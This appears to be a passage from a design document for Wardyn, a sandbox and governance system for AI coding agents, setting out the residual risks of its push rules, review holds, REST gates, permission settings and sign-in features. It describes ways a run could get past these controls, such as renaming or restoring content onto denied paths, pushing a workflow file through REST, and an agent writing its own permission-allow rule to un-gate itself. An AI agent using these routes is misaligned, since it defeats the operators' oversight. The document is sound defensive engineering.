- A correctly configured multi-user Kubernetes deployment (a registered RuntimeClass, a floor the chart's values actually advertise, `WARDYN_OIDC_ROLE_MAP`, a People-step mapping or an operator allowlist set) never trips any of the three,
  - so the funnel exists for the FIRST-run and misconfiguration cases this gate was built for, and simply never fires again once an install is healthy
  - — which is the intended shape (the same "a place you go, not a wall you are trapped behind" principle `setup-gate.ts` already documents),
  - stated here as a residual because it means the gate's absence is not, by itself, evidence the install is fine:
    - an operator who wants that assurance still reads the checklist, not just whether the funnel opened.

### Push content rules read the pack, and the forge for what it leaves out

- A run whose policy sets `push_rules` has its brokered git pushes inspected before they are forwarded:
  - the broker buffers the receive-pack request, reads which paths the push would introduce, and refuses one
    - that carries a denied path,
    - that is larger than the run's inspection ceiling,
    - or that cannot be read from its own bytes.
- Every brokered git lane enforces it (the GitHub App, `git_pat` and Azure DevOps Entra lanes), on the same trigger, and independently of branch-namespace confinement.
  - A `git_push_any_branch` opt-out says where a push may land and does not switch off what it may contain.
- It governs what reaches the forge, not whether a credential is issued.
  - git's `GET info/refs?service=git-receive-pack` precedes every push and mints (or reuses) the lane's credential, so an approval-gated single-use grant is spent there even when the push that follows is refused.

What the pack can and cannot show, and why every gap is closed toward refusal:

- **A pack does not say where a tree it leaves out used to stand.**
  - It carries only the objects the forge lacks, wherever the new tree puts them, and under branch-namespace confinement the pushed commit's parent stays on the forge, so the pack holds no pre-image to diff against.
  - A directory the forge already stores therefore looks the same whether the push left it alone,
    - moved it there (`git mv docs/ci infra` with `pack.useSparse=false`),
    - staged it under an allowed name in an earlier push of the same run and renamed it onto a denied one,
    - or restored it — or the whole root tree — from an older revision.
  - Until this was closed, the inspector skipped such a directory, so each of those placed arbitrary content at a denied path unread; all three were reproduced with a stock git client.
  - Now a directory the pack does not carry is reported as one opaque entry (`internal/gitpack`'s `Change.Opaque`),
    - matched when a deny pattern could match beneath it ([`internal/egress/proxy/push_rules.go`](../internal/egress/proxy/push_rules.go)'s `matchesBeneath`),
    - and compared with the same path in the commit the push builds on, read from GitHub's REST API with the run's own credential ([`internal/egress/proxy/push_forge.go`](../internal/egress/proxy/push_forge.go)):
    - trees only, one level per request, never file contents.
  - The same mode and object id there — a content address — means the push left it unchanged, and it passes; anything else refuses.
  - A moved, staged-and-renamed or restored directory is not what the commit the push builds on held at that path, so all three reproductions stay refused.
- **The forge holding an object is not the repository vouching for it.**
  - A commit may name any object id as its parent, and GitHub serves every fork's objects through each repository in the network.
    - So a commit pushed only to a fork could otherwise vouch for its own content at a denied path.
  - A parent counts only when GitHub's compare API reports it inside the current history of the default branch or a branch the push updates.
    - An updated branch counts only at the forge's tip, which must equal the push's stated old value.
  - A merge passes an entry that matches any counted parent.
    - An updated branch may hold only its tip's entry at each deny or review path ([`push_forge_tip.go`](../internal/egress/proxy/push_forge_tip.go)), so an older parent restores nothing; for `max_file_size_mib` and `deny_new_executables` it still can.
- **History a push re-sends is taken out the same way.**
  - A clone whose base is no longer a tip the forge advertises re-sends its history, and the first commit of that history reads as though the push added every file the repository has.
  - The carried commits GitHub places in that same current history are taken out (`internal/gitpack`'s `Result.Settle`) and the push is judged against them; a commit once found new is never taken as held.
- **Building on an older commit of the default branch keeps what that commit held at a denied path.**
  - This is the stated residual of comparing with the commit a push builds on.
    - A run that checks out an older commit of the default branch, or never pulls after a workflow changed there, can push a branch whose workflows are the older ones.
  - The rule is that a push does not change a denied path relative to the commit it builds on, not that every branch carries the newest version of it.
  - That includes a workflow the default branch has since changed or fixed, and GitHub runs an `on: push` workflow from the pushed commit's own copy.
- **When the comparison cannot be made, the strict reading stands.**
  - A forge other than GitHub, a push that builds on no counted commit, a read that fails, answers other than `200` or comes back truncated,
    - and a comparison needing more than 64 reads or 20 seconds all refuse the push,
    - and the refusal names the reason.
  - The reads happen only for a push the pack alone would refuse, while it holds the sidecar's inspection budget.
- **A symlink or submodule is opaque the same way.**
  - It is a leaf in the pushed tree, but a checkout resolves paths beneath it to content no tree entry names — `infra -> stage` makes `stage/prod/main.tf` readable as `infra/prod/main.tf`, and a submodule's contents come from another repository.
  - One at or above a path a deny pattern could match refuses the push.
  - Every mode git does not check out as a regular file counts.
- **Removals are invisible.** These rules judge what a push introduces. A push
  that deletes a denied path is not a rule match, and one that removes a file at a
  `require_review_paths` path is not held, on any forge: deleting it, renaming it out,
  or replacing a directory or parent directory at or above the pattern with a file.
  The forge's own branch policy is what protects that file. On GitHub, a force-push
  that rewinds a branch also drops review-path content without a hold; Azure DevOps
  refuses it.
- **Root-level files are always reported.**
  - The root tree is always in the pack, so every file at the repository root is named whether or not the push touched it.
  - One the pack does not carry is compared with the commit the push builds on like any other entry, so a pattern naming a root-level file refuses only a push that changes it
    - — including a blob the forge already stores, re-introduced at that path by a rename, which is not what the base held there.
- **A pattern that would match nothing is refused, not stored.**
  - An entry with an empty, `.` or `..` segment is refused at write time, a trailing `/` reads as `/**`.
  - And an entry that reaches the broker unvalidated refuses every push rather than being ignored (`types.DenyPathSegments` is the one reading both sides use).
- **Inspection is memory-bounded as well as size-bounded.**
  - A push is a small body the agent chooses that inflates to what `internal/gitpack`'s ceilings allow.
    - Four compressed 31 MiB blobs are a 34 KB request.
    - And the proxy sidecar has a hard 256 MiB cap.
  - Inspection takes the same process-wide scan and retained-bytes budgets as LLM request scanning, and a push that cannot get them in time is refused, never forwarded unread.
  - A push takes the whole budget (`internal/egress/proxy`'s `inspectPush`), so it is inspected alone.
  - One inspection is bounded beyond its body at about 296 MiB, as `internal/gitpack`'s package comment breaks down:
    - `maxInflatedBytes` (128 MiB) of inflated objects,
    - per-object bookkeeping held under 160 bytes an object by `maxObjects` (200,000; about 30 MiB),
    - a change set of at most `maxChanges` entries,
    - at most `maxPathBytes` (64 MiB) of path text kept by the tree walk (tree entry names are capped at
      `maxEntryNameBytes`, 4096 bytes, and a tree with more entries than the walk has left is refused before it is
      read into memory),
    - plus one delta result (up to `maxObjectBytes`) that is built before it is charged.
  - Before #250 the object ceiling was 1,048,576, and a legal 16.8 MB pack of that many near-empty blobs was inspected while holding 656 MiB; it is now refused as uninspectable.
  - The residual is that the ceilings are not sized jointly to the sidecar:
    - a 64 MiB body (the most `max_inspect_pack_mib` admits) inflating to every ceiling at once, beside a full 64 MiB retained-bytes budget, would pass 256 MiB,
    - and the inflation ceiling is the term to lower if that shape matters.
- **The key lane is not covered at all.**
  - An `ssh_key` grant is an opaque tunnel with no broker seam, so a policy that sets `push_rules` while `ssh_key` is the run's only git-capable grant is graded a medium-risk warning ([`internal/composer/risk.go`](../internal/composer/risk.go)) rather than enforced.
  - A name-based deny does not bind an IP literal, the same standing caveat branch-namespace confinement carries.
- **What is unreadable is refused, not waved through.**
  - A thin pack, a body in a content-coding, a malformed pack, a pack past one of `internal/gitpack`'s ceilings, and a `deny_paths` list too long to evaluate in bounded time all answer the same refusal.
  - An unevaluated rule never reads as a pass; the cost is that a client which ignores the `no-thin` the broker advertises cannot push at all while rules are set.

### A push held for review is decided by an admin, on what the broker could read

- `push_rules.require_review_paths` turns a matching push into a held request and a `push_content` approval ([`internal/egress/proxy/push_hold.go`](../internal/egress/proxy/push_hold.go), `Proxy.holdPush`) instead of a refusal.
- It inherits every reading the deny rules have:
  - the same matcher, the same forge comparison, the same fail-toward-matched handling of what cannot be compared.
  - So a directory the push does not carry and the forge cannot clear is held, not waved through.

The residuals particular to holding:

- **The admin decides on paths, not content.**
  - The card names the repository, the ref, the credential, up to ten matched paths, the count and the commit ids; it does not show a diff.
  - Who the credential belongs to (`acts_as_kind`, `acts_as_label`) is resolved by the control plane from the run's own grants (`Server.pushActsAs`) and a raise that carries its own is refused.
    - So a sidecar cannot put a different name on the card.
  - An admin who approves without reading the commits on the forge approves whatever they carry at those paths.
- **Deny beats review, and oversize or unreadable never holds.**
  - A path both lists match is refused (`inspectPush` evaluates the review list only when no deny path matched), and a push the inspector could not read is refused before either list is consulted.
    - Holding it would ask a person to approve a push nobody inspected.
- **An approval covers commits, for the repository and branch it named, and sticks for the run.**
  - The dedup key is the whole scope:
    - repository, refs, sorted commit ids and a digest of every matched path (`types.PushContentScope`; the sidecar's `pushScope` keys its memory the same way).
    - So a repacked retry of the same push is forwarded on an approval already given and a denial refuses the same push again without asking.
  - The same commits pushed to another repository or branch the run can reach are a new question and are held again: an approval of content for one destination is not one for every destination.
  - The sidecar's memory (`pushHolds`) is per process and bounded, so a restarted sidecar asks again.
- **Members cannot decide one, not even on their own run.**
  - `authorizeUserDecision` keeps members to `egress_domain` (and their own Azure DevOps escalations); a member approving their own run's workflow-file edit is the exfiltration the rule exists to stop.
  - A security operator decides any kind, as today.
- **Unattended runs refuse instead of holding.**
  - A non-interactive run (`proxy.Config.Unattended`, stamped at dispatch from the run's own flag) has nobody to ask.
    - So a review match is refused with no approval raised, and the control plane refuses such a raise too (`admitPushContentRaise`).
  - The flag is control-plane-authored; the sandbox cannot set it.
- **A hold costs the sidecar a connection, and its buffer only when small.**
  - A push of at most 1 MiB (`maxHeldPushBytes`) stays charged to the retained-bytes budget for the whole hold (at most 600 seconds), and at most `maxPushHoldsActive` pushes are held at once; past that a push is refused, never forwarded.
  - A larger push gives its buffer back once the hold starts, so it cannot crowd out LLM inspection.
    - Approved, it is refused with a reason git prints: push the same commits again, which the approval lets through.
  - The hold is taken after the push's share of the scanning budget is given back, so it holds none of it.
- **The Azure DevOps Entra lane runs the rules before its capability gate.**
  - `Proxy.serveADOGit` inspects a push that moves a ref (`applyPushRules`) before `awaitADOCapability`, so nobody is asked for `code_write` on a push the rules refuse, and a review hold is decided before any capability hold.
  - Its refusals are the plain `403` the other lanes give, so git prints `HTTP 403`, with two exceptions the agent can act on.
  - A push whose paths could not be worked out, and a review match on an unattended run, take the lane's receive-pack-status refusal, so git prints the reason.
  - For `require_review_paths`, `deny_paths`, `max_file_size_mib` and `deny_new_executables`, what the pack does not carry is compared through the Azure DevOps Git REST API ([`internal/egress/proxy/push_forge_ado.go`](../internal/egress/proxy/push_forge_ado.go)): the receive-pack is read before Azure DevOps has its objects, so the base commit's trees are all it can show, in the repository the push names, with the lane's credential.
  - Any failure, a paged or partial answer, a commit the server does not know, or a branch moved other than forward keeps the strict reading, as on a forge with no reader.
- **The Azure DevOps REST door is governed too, and fails closed.**
  - The same per-person credential writes content through REST: Git Pushes - Create carries files inline.
  - Until this was closed a REST push adding `.github/workflows/exfil.yml` under `deny_paths: [".github/**"]` answered `201`, and its protected-ref escalation was one the run's owner may decide.
  - With push rules set the REST gate (`Proxy.governADOContent`, before the capability check) reads a push body path by path through `adoscope.ParsePush`
    - — the same matcher, deny before review, the same `push_content` hold and unattended refusal —
    - and refuses every other route `adoscope.ClassifyContent` finds putting content on a branch without naming it
      - (import, server-side commit/merge/cherry-pick/revert, fork sync, annotated tag, a ref pointed at a commit, a pull-request completion or auto-complete, a wiki page, a TFVC check-in),
    - and any push body it cannot read whole.
  - What remains: a REST push's content is judged by the paths it names, and a folder path is matched as though anything could lie beneath it.
    - The list of content-writing routes is closed, so a route Azure DevOps adds later is outside it until someone adds it.
    - Writes the capability catalogue does not recognise are already refused as unclassified.
  - Routes are judged on the EFFECTIVE method (`X-HTTP-Method-Override` applied, as the service applies it).
    - And on a content resource any write verb is content: an override can turn a push into something ParsePush does not read, never into a non-write.
- **Content-free pull-request actions still pass.**
  - A reviewer's vote (`PUT …/pullrequests/{id}/reviewers/{reviewerId}`) and a pull-request status (`POST …/pullrequests/{id}/statuses`) carry no content and are left to the capability gate.
    - So a run holding the capability can satisfy the last policy a pull request was waiting on and let a merge a human already set to auto-complete go through.
  - What merges is the pull request's source branch, and every commit on it came in through a governed door — a git push or a REST push judged by these rules.
    - So nothing ungoverned enters.
    - The residual is WHEN an armed merge lands, not WHAT it carries.
  - Creating or updating a pull request so that it completes, or sets auto-complete, is refused while the run has push rules.
- **The GitHub App lane has no REST door, and a `git_pat` lane has one only when its grant sets `api: true`.**
  - The brokered credentials never reach the sandbox, their broker routes admit only the three smart-HTTP endpoints (`validGitRest`), `api.github.com` is denied to a brokered run's egress (`confineGitBrokerEgress`).
    - And the broker's own GitHub API calls are `GET`s (`forgeRepo.get`).
  - Since 0.9 a run with a GitHub CLI component reaches `api.github.com` through that component's door alone (residual #64(o)). The door refuses a REST write to a repository's content or refs.
  - A `github_token` grant with no repository declared is not brokered at all.
    - The Git credential helper stays its credential path, but the mint reads the repository list from the grant's stored scope and refuses an empty one, so it yields no token (`MintInstallationToken`, [`internal/broker/github.go`](../internal/broker/github.go)).
    - Were a token ever to reach the sandbox this way, neither the git nor the REST door would govern it, the same standing ceiling as `ssh_key`.
- **The `git_pat` forge API door is a closed operation table.**
  - A grant with `api: true` (GitLab and Gitea; Bitbucket Server only with `WARDYN_GIT_PAT_API_BITBUCKET_SERVER`) reaches its forge's REST API through a gate on the MITM path (`patAPIAdmit`, [`internal/egress/proxy/pat_api.go`](../internal/egress/proxy/pat_api.go)), beside the Azure DevOps gate.
  - The proxy terminates only the grant's own host, on 443.
  - A request is admitted only when
    - its effective method and path equal a row of the forge's table under a repository the grant's `repos` names,
    - and every field it names, in the query string or a JSON, form-urlencoded or multipart body, is one the row admits.
  - The admitted rows are creating a merge or pull request, commenting on a merge or pull request or an issue, and the enumerated reads of a repository's own data.
  - The gate runs before the PAT is minted and before anything is sent upstream, and the PAT is never an injection rule, so a refused request spends neither.
    - An approval-gated single-use grant keeps its one mint.
  - It refuses merge and auto-merge, writes to repository files and commits (they bypass the receive-pack content and branch checks),
    - GraphQL and search, project metadata, variables, hooks, keys, tokens, members and exports,
    - a numeric project id, a body or query field that names a project (`target_project_id` and the like), a cross-repository head,
    - a method override that names another method than the request line, an encoded body, a body it cannot parse or read whole,
    - and any request on the plain forward lane.
  - What remains: the PAT is exactly as broad as its issuer made it everywhere outside Wardyn; `repos` narrows which repositories, not which branches; a created merge or pull request is not a merge, but a human or the forge's own auto-merge setting may merge it; GitLab runs a slash command at the start of a comment line, so a line that starts with "/" is refused rather than inspected; a request form a table does not list is refused, so a route a forge adds later is outside the table until someone adds it; a policy that also allows the forge host directly reaches it without the PAT, as for every brokered lane; and the host must be allowed in the run's egress domains for the tunnel to open at all.

### Hold-lane settings sources and managed permission rules

- Claude Code resolves `permissions.allow` rules before it asks the `--permission-prompt-tool`, so on a `tool_approvals=hold` run a matching rule runs the tool and `wardyn-toolgate` is never consulted (#358).
- Since 0.8 the hold lane in [`deploy/images/claude-code/agent-run`](../deploy/images/claude-code/agent-run) passes `--setting-sources user`, which keeps the workspace's `.claude/settings.json` and `.claude/settings.local.json` out.
- Managed settings (`/etc/claude-code/managed-settings.json`) are not a selectable source and still load.

**What the flag does NOT cover:** user scope, `~/.claude/settings.json` inside
the sandbox, is still loaded, and the agent runs as the uid that owns it.

- An agent that writes its own `permissions.allow` rule there would be un-gated for every later `claude` process that reads it, such as a child `claude` it starts.
- What closes that is the root-owned managed settings file with `allowManagedPermissionRulesOnly: true` (and `allowManagedHooksOnly: true`), which drops repository and user rules and hooks alike.
- wardynd delivers managed settings to every hold run, including one no rubric bound (`internal/agentpolicy`). A hold run with no level, at unlocked L2 or at L3 gets L1's document; one at locked L2 keeps the locked L2 document. The launch flag holds its permission mode to `default`.
- A runner that does not deliver managed files, or cannot vouch for them (krun), refuses a hold run whose hold governance imposed: a profile's tool rules, autonomy level L1, or `harness_inner_walls.approvals: wardyn` or tool rules in the ceiling, a stored or default policy, or an agent's rules (`holdImposedBy`, `governanceAuthored`). Create refuses it where the runner is known, dispatch refuses a run that waited for a slot, and a move refuses such a destination (`moveSettingsFallback`).
- A hold the person chose, including rules in their own `inline_policy`, still launches there under the flag alone, and its `run.agent_policy.write` audit row records `delivered: false` with the reason.
- Both shipped runners (Docker, Kubernetes) deliver it; a krun sandbox receives it but the row records it as unverified.
- **Locked L2 [0.9].** A rubric's `agent_guardrail_locks` adds `allowManagedHooksOnly` and `allowManagedPermissionRulesOnly` to the claude-code L2 document (`variant: l2_locked` on `run.agent_policy.write`).
  - It omits `disableBypassPermissionsMode`, so a hold run at locked L2 lacks L1's bypass-refusal backstop. The drift probe pins `--permission-mode manual` overriding the document's `acceptEdits`.
  - The pinned CLI probe verifies repository SessionStart hooks do not run under the bypass flag, with an unsuppressed control. Other hook types and hold-lane flag combinations remain outside that probe.
- **Interactive tool rules [0.9].** An interactive Claude Code run carries its tool rules as exact-name `permissions.allow`, `ask` and `deny` entries, with `allowManagedPermissionRulesOnly`, in the root-owned managed settings file (`WithToolRules`).
  - A deny and an ask under the bypass flag were measured once, by hand, on the pinned CLI version. The in-tree drift probe re-checks only that a denied built-in tool is absent from the session.
  - Generation fails closed: any error refuses the run, and each tool name is validated as an exact name.
  - **Accepted residual.** A policy or ceiling `*: deny` has no Claude Code equivalent, so an interactive run does not block an unnamed tool: Claude Code's own mode answers it.
    - That is a prompt in default mode, and none when the session was seeded in bypass mode (`seed_auto_tools` at L2 or above), which only the L0 and L1 documents lock off.
    - Named rules still hold in bypass mode: the managed settings document carries them, so a managed deny removes the tool and a managed ask still prompts.
    - A governance profile whose tool rules hold or deny refuses `seed_auto_tools`. So only a tool that no rule names runs unasked on such a run.
  - A runner that cannot deliver managed files refuses a rule-carrying interactive run at dispatch, not at create. The vendor's behaviour must be re-proved on every CLI bump.
- The flag is on the hold lane only: the autonomous lane already runs every tool (`--dangerously-skip-permissions`), and the interactive lanes have no Wardyn gate in the path.
- The approver there is the human in the pane.
- codex-cli has no hold lane, so there is no gate for a repository config to pre-empt.

### CLI sign-in: the session secret lives on the laptop (opt-in)

`WARDYN_CLI_SIGN_IN` (off by default) lets `wardyn login` sign a CLI in through the console. The CLI then holds a
session secret (`wdc_`), an Ed25519 device key and a 1-hour access token (`wdn_`, kind `cli_access`). The secret and the
key DO live on the laptop: in the keychain (macOS Keychain, Windows Credential Manager, the Linux Secret Service), or,
on a computer with no keychain, in a file only its owner can read. The server keeps only a SHA-256 of the secret.

What protects it:
- A copied secret alone cannot refresh. Every refresh and token call carries a signature by the device key over the
  organisation origin, the route, the session id, the SHA-256 of the secret and the time (within 5 minutes), so a secret
  taken from a log, a TLS-inspecting proxy or one file of a backup is refused, and a refused proof changes nothing.
- Every refresh rotates the secret. A secret the session already rotated past, presented with a valid proof, ends the
  session and every token it holds, with a `cli.session.reuse_detected` row.
- Every refresh re-checks the cuts a browser session honours: a person revoke, a sessions cut (Sign out everywhere, a
  console sign-out, an identity-provider back-channel logout), deactivation, the role stamp
  (`WARDYN_ROLE_STAMP_TTL`) and the `api_token` feature. A revoke, Sign out everywhere, a console sign-out and a
  per-computer sign-out also end the session and stop its access and admin tokens at once, in the same transaction as
  the cut, so nothing waits for the hour.
- A session lasts 30 days by default (`WARDYN_CLI_SESSION_TTL`, at most 90), ends after 7 days without a refresh
  (`WARDYN_CLI_SESSION_IDLE`), and the file store is capped at 7 days. The access token lasts 1 hour at most and never past
  the sign-in's idle end, so a role or feature change reaches a live CLI within the hour, and a computer that goes
  idle stops being accepted at its idle end.
- A CLI token is accepted only while its sign-in is live: not signed out, not past its lifetime and not idle. The
  check reads the sign-in on each request made with a CLI token. A deadline that passes while one request is in
  flight is not stopped.
- An admin's `cli_access` token acts as role `user`. Admin work needs `wardyn login --admin`: a fresh browser approval
  that gives a `cli_admin` token of at most 1 hour (never past the sign-in's idle end), never renewed, which ends
  with its session.
- A CLI token cannot mint an API token or approve another sign-in: the mint guards refuse token callers.

What it does not stop:
- Code already running as the person (malware, a compromised tool) can read the keychain item through the same
  system call the CLI uses, or read the file, and so holds both the secret and the key. It can refresh until the
  person's next refresh trips reuse detection, or until a revoke. The keychain protects against copying, sync and
  backups, not against code running as the person; the file does not protect against backups either. An organisation
  that wants no file sets `WARDYN_CLI_FILE_STORE=false`.
- The key is bound in software, not hardware (no Secure Enclave or TPM key).
- The 1-hour access token is a plain bearer: whoever copies it uses it until it expires or the session ends.
- The store the CLI reports (keychain or file) is self-asserted, so the 7-day cap and `WARDYN_CLI_FILE_STORE=false`
  guard against accident, not against a modified CLI.
- Nothing re-checks the identity provider during a CLI session. A person removed only at the identity provider keeps
  CLI access until the first of the role-stamp TTL, an admin revoke, SCIM deactivation or the session's end, 30 days by
  default; a browser session lasts at most 24 hours. Pair CLI sign-in with `WARDYN_ROLE_STAMP_TTL` (24 hours makes the
  window match the browser's longest).
- Paste-back sign-in (`WARDYN_CLI_PASTE_SIGN_IN`, off by default) can be phished more easily than the loopback
  redirect. Its code works once and lasts 5 minutes, the request 10, and the approve page shows the computer name, the
  code and whether the request came from the approver's own address; that address check is advisory.

### Endpoint sign-in with no identity token (opt-in, per provider row)

`oidc.require_id_token: false` on a `custom_endpoint` row signs people in against an authority that never grants `openid`.

- It is allowed only with `identity_binding: none`, which already ties nothing about the authority's identity to the console person. The `console` binding is refused with `false` and keeps requiring a verified identity token.
- No identity token is requested. One sent anyway is ignored: not verified, stored or logged. No issuer or subject is recorded, so a review shows no platform account for that sign-in; the capture audit row says `id_token: not_required`.
- State, PKCE, the session's person, the one-use callback and the authority and TLS checks are unchanged. The mode is part of the row's sign-in address, so changing it deletes the row's stored sign-ins and refuses a callback or redemption made under the other setting.

### The unauthenticated metrics listener (opt-in)

- `WARDYN_METRICS_LISTEN` (Helm `metrics.listener.enabled`, off by default) opens a second, plain-HTTP listener that answers `GET /metrics` with **no credential** and `404` to everything else (`api.Server.MetricsListenerHandler`, [`internal/api/metrics_listener.go`](../internal/api/metrics_listener.go)).
- `/metrics` on the console port keeps its `requireOperator` gate.
- Boot refuses a metrics address equal to the console, internal, SSH or UI-sandbox listener, so the open route never sits on an address an authenticated route uses.
- The `otlp_metrics` block of `WARDYN_AUDIT_SINKS` (off by default) pushes the same series to a collector the operator names, with no audit row (`OTLPMetrics`, [`internal/audit/sinks/otlp_metrics.go`](../internal/audit/sinks/otlp_metrics.go)).
  - The push adds one value the body does not carry: the replica's host name, prefixed by `WARDYN_AUDIT_SOURCE` when set. On a laptop the host name can name its owner.

**What a reader who reaches the port learns.**

- The same body the gated route serves:
  - fleet and capacity counts (active runs by state, unschedulable runs, CPU and memory reservations per runner kind, the age of the oldest active run, runs finished by terminal state, launch and start-wait latency),
  - approval decisions, credential-mint, credential re-auth and AWS SSO sign-in-renewal outcomes, egress-deny and auth-failure volumes,
  - audit spool, sink and partition health, sweep tick times, the eBPF sensor's event counts,
  - and the operator's approval-notification channel ids.

The labelled series, every label, and where its values come from:

| Series | Label | Values come from |
| --- | --- | --- |
| `wardyn_runs_total` | `state` | the terminal run states (`types.RunState`) |
| `wardyn_runs_active` | `state` | the non-terminal run states (`types.RunState`) |
| `wardyn_runs_cpu_millis_held`, `wardyn_runs_memory_mib_held` | `runner` | the runner kind recorded on the run (`runner_kind`, else `runner_target`): `docker` or `k8s` |
| `wardyn_approval_decisions_total` | `decision` | `approved` or `denied` (`approvalDecided`) |
| `wardyn_drive_refusals_total` | `reason` | the closed `driveRefusalReasons` list |
| `wardyn_runner_pool_queue_depth`, `wardyn_runner_pool_slots_used` | `pool_id` | the runner pool's id (a UUID, never its name or owner) |
| `wardyn_runner_pool_queue_wait_seconds` | `outcome` | the closed `queueOutcomes` list (`started`, `timeout`, `cancelled`, `refused`) |
| `wardyn_sso_refresh_total` | `outcome` | the closed list `success`, `spent`, `transport_error`, `unavailable` |
| `wardyn_credential_reauth_total` | `outcome` | the closed list `requested`, `resolved`, `expired`, `cancelled`, `timeout` |
| `wardyn_run_start_wait_seconds_sum`, `_count` | `reason` | the closed `startWaitReasons` list (Kubernetes wait reasons, else `other`) |
| `wardyn_audit_sink_drops_total` | `sink` | the sink type's name: `webhook`, `syslog` or `file` |
| `wardyn_approval_notify_failed_total`, `wardyn_approval_notify_suppressed_total` | `channel` | **the operator's** channel ids in `WARDYN_APPROVAL_NOTIFY` (`internal/notify`, grammar `[a-z0-9_-]{1,32}`) |
| `wardyn_sweep_last_tick_seconds` | `sweep`, `result` | the `internal/sweephealth` sweep names; `attempt` or `success` |
| the five `wardyn_audit_delivery_*` series | `destination` | the one checkpoint destination, `webhook` (`AckedDestination`) |
| the four `wardyn_groundtruth_*_total` series | `node` | the node name its sensor reports, empty for the Compose sensor |
| `wardyn_groundtruth_observed_by_kind_total`, `wardyn_groundtruth_observed_by_kind_live` | `kind` | the closed `groundtruthKinds` list (process exec, network connect) |

- Every other series is unlabelled.
- **No label carries a person or a run identifier**, and none carries a secret or a URL: every value but two comes from a closed list in the code.
- One exception is `channel`: Wardyn writes only the id the operator chose, never a person or run, but the grammar does not stop an operator naming a channel after a person or a team.
  - And that name is then readable here.
- The other is `node`, a cluster node's name. `/healthz` shows it to a signed-in caller only.
- Choose neutral channel ids when the listener is on.

**Who can reach it.**

- The chart keeps the port off the Service and gives it its own NetworkPolicy ingress rule:
  - by default pods in the release namespace that are not run pods (`wardyn.managed` absent, the same exclusion the SSH and UI gateway rule uses),
  - or the peers in `metrics.listener.from`, where a peer with an empty `namespaceSelector` and no `podSelector` is refused at render.
- Two cases widen that.
  - With `networkPolicy.enabled=false` the chart renders no rule, and the port is open to the whole pod network.
  - Outside the chart (compose, a host install) the bind address and the host firewall are the only control.

### The advertised SSH ProxyCommand (opt-in)

- `WARDYN_SSH_PROXY_COMMAND` (Helm `ssh.proxyCommand`, unset by default) is advisory copy.
- wardynd publishes it on `/healthz` as `ssh.proxy_command`, and each person's own `ssh` executes it on their computer when they connect ([SSH on a 443-only estate](../docs/operations/ssh-443-only.md)).

**The controls.**

- The daemon never runs the value.
- `wardyn run ssh` runs it only with `--advertised-proxy`; without the flag it shows the command and runs nothing.
- The console card and the CLI apply the daemon's own rule again (`cliutil.CheckSSHProxyCommand`, [`ui/src/app/lib/ssh-proxy-command.ts`](../ui/src/app/lib/ssh-proxy-command.ts)) and refuse a value that fails it.
- Boot refuses a value with a control character, a newline or a single quote, or one over 512 bytes, so the value cannot break out of the single-quoted `-o ProxyCommand='<value>'` that the card and the CLI print.

**The residual.**

- Those checks bound the value's shape, not what it does.
- Whoever can set the value runs a command on the computer of every person who connects, the same class as whoever sets the chart's image.
- The card's copy-paste command and the `--print` and `--config` output are run by the person, so a person must read what they paste.

### AI gateway run identity (opt-in)

- An admin can turn this on per model provider, so a gateway in front of a model learns whose call it is.
- **It is off by default.** The token format is `1`. The key set's address is stable; a move is announced a minor release ahead.
- The disclosure, word for word: "When on, each model call to this gateway carries a signed token naming the person, the run and the runner."
- A `custom_endpoint` row may opt in, and so may an `anthropic_api_key` or `openai_api_key` row with a `base_url`, a `bedrock_bearer` row with a `bedrock.base_url`, and a `bedrock_sso` row while `WARDYN_AWS_SIGV4_AT_PROXY` is on. Every other kind is refused at save, `anthropic_subscription` included.
- A `bedrock_sso` row's gateway must be on a name AWS does not own (`proxy.AWSProviderOwnedHost`), checked at save and again when the proxy loads its config, so the token never goes to AWS.
  - The proxy signs each call as the person for `bedrock-runtime.<region>.amazonaws.com` and sends it to the gateway, which forwards it unchanged ([Bedrock with SSO sign-in](../docs/operations/ai-gateway.md#bedrock-with-sso-sign-in)).
  - The role credentials stay in the proxy. A run the install no longer signs at the proxy is refused rather than given them in the sandbox.
  - The gateway sees each signed call, never the secret key. It cannot change the call or send it elsewhere, but it can send it again, more than once, for a few minutes.
  - Wardyn cannot make the gateway strip `X-Wardyn-Identity` before it forwards to AWS. One that does not sends the token on to AWS.
- `wardynd` signs an ES256 token per run and provider, valid for 60 to 600 seconds (600 unless the provider sets `token_lifetime_seconds`) and minted again at half-life (`gatewayidentity.Signer`).
- `wardyn-proxy` asks for it, holds it in memory and sends it as `X-Wardyn-Identity`, only on a request matching the provider's route: host, exact port and path prefix (`Proxy.gatewayRouteFor`).
- The gateway verifies it against an anonymous key set, `GET /.well-known/wardyn-experimental/gateway-jwks.json`. [The AI gateway identity key](../docs/operations/secrets-and-keys.md#the-ai-gateway-identity-key) covers the key's storage and rotation.
- When the gateway asks in the TLS handshake, `wardyn-proxy` also presents a client certificate naming the run (one URI SAN, the run's SPIFFE ID: `spiffe://<trust domain>/workload/<owner>/<name>/run/<run id>` for a run a workload launched, `spiffe://<trust domain>/agent-run/<run id>` for any other), signed by a CA of its own, `wardyn-gateway-client-ca`, and living no longer than the token (`gatewayCertHolder`, `gatewayidentity.Authority`).
  - Its key is made in the proxy and never leaves it; wardynd signs the public half after the same checks as a token (`Server.gatewayCertAdmit`).
  - A connection keeps the certificate it opened with, so the token, checked on every call, is what ends a cut run's access within its lifetime.
  - The certificate never stands alone. The proxy presents it on any connection to a route's host and port, and it names only the run, not the person or the audience; a gateway must check the token too.
  - A gateway that requires the certificate refuses a sandbox's own tunnel, which has none. Tested against Go's TLS server only, not a named gateway.
  - With no usable certificate, or when the gateway names only other CAs, the proxy sends none, so a TLS front that only asks for one lets the call through.

**Off changes nothing.**

- On an install that never turned identity on, no key row exists. A run started with it off holds no route, so nothing is requested, signed or stripped.
- Turning it off later keeps the key row and the routes of runs already started, and refuses new mints (`gatewayProviderOn`). A run already holding a token keeps stripping the gateway headers and signing with it until it expires, within 600 seconds; its calls on that route are then refused. Runs started afterwards hold no route for it.
- With no provider on, the mint and the key set answer as paths no route holds, and on a run with no route a sandbox's own `X-Wardyn-Identity` passes as any other header does.
- A gateway verifying that header still refuses a forged value by its signature.

**A sandbox reading the token.**

- Wardyn places no copy in the sandbox. The proxy config holds routes, never a token or a key, so the sealed `run_proxy_configs` row holds neither.
- The token never reaches a decision row's `Cause`, the shaped error to the sandbox, `slog` or the runner audit spool. Tests pin this against a fake control plane whose refusal body carries a token (`TestGatewayIdentity_RefusalBodyNeverRepeated`, `TestGatewayIdentity_SpoolHoldsNoToken`).
- A response on a route is always scrubbed, whatever `WARDYN_PROXY_RESPONSE_SCRUB` says, in its header values and its body (`Proxy.relayGatewayRoute`).
